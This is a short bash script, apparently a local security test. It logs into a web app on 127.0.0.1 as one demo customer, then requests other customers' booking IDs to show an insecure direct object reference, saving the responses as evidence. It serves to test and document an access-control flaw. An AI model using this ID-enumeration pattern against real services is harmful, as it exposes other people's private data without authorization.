#!/usr/bin/env bash
# Local IDOR test. Only targets 127.0.0.1 (your own machine). Writes evidence to a file.
# Usage: ./run_idor_test.sh [output_file]   (start the app first)
BASE="http://127.0.0.1:5000"
OUT="${1:-evidence.txt}"
JAR="$(mktemp)"
: > "$OUT"
step() { echo -e "\n=================================================\n### $1\n=================================================" >> "$OUT"; }
req() { # description, curl args...
  local d="$1"; shift
  step "$d"
  echo "\$ curl -i -b cookies.txt -c cookies.txt $*" >> "$OUT"
  curl -s -i -b "$JAR" -c "$JAR" "$@" >> "$OUT"
  echo >> "$OUT"
}
req "1. Customer A logs in (POST /login)" -X POST -d "username=customerA&password=demo123" "$BASE/login"
req "2. Customer A opens own booking list" "$BASE/bookings"
req "3. Customer A opens OWN booking 101 (expected, allowed)" "$BASE/bookings/101"
req "4. Customer A changes ID to 201, which belongs to Customer B" "$BASE/bookings/201"
req "5. Customer A changes ID to 301, which belongs to Customer C" "$BASE/bookings/301"
rm -f "$JAR"
echo "Evidence written to $OUT"
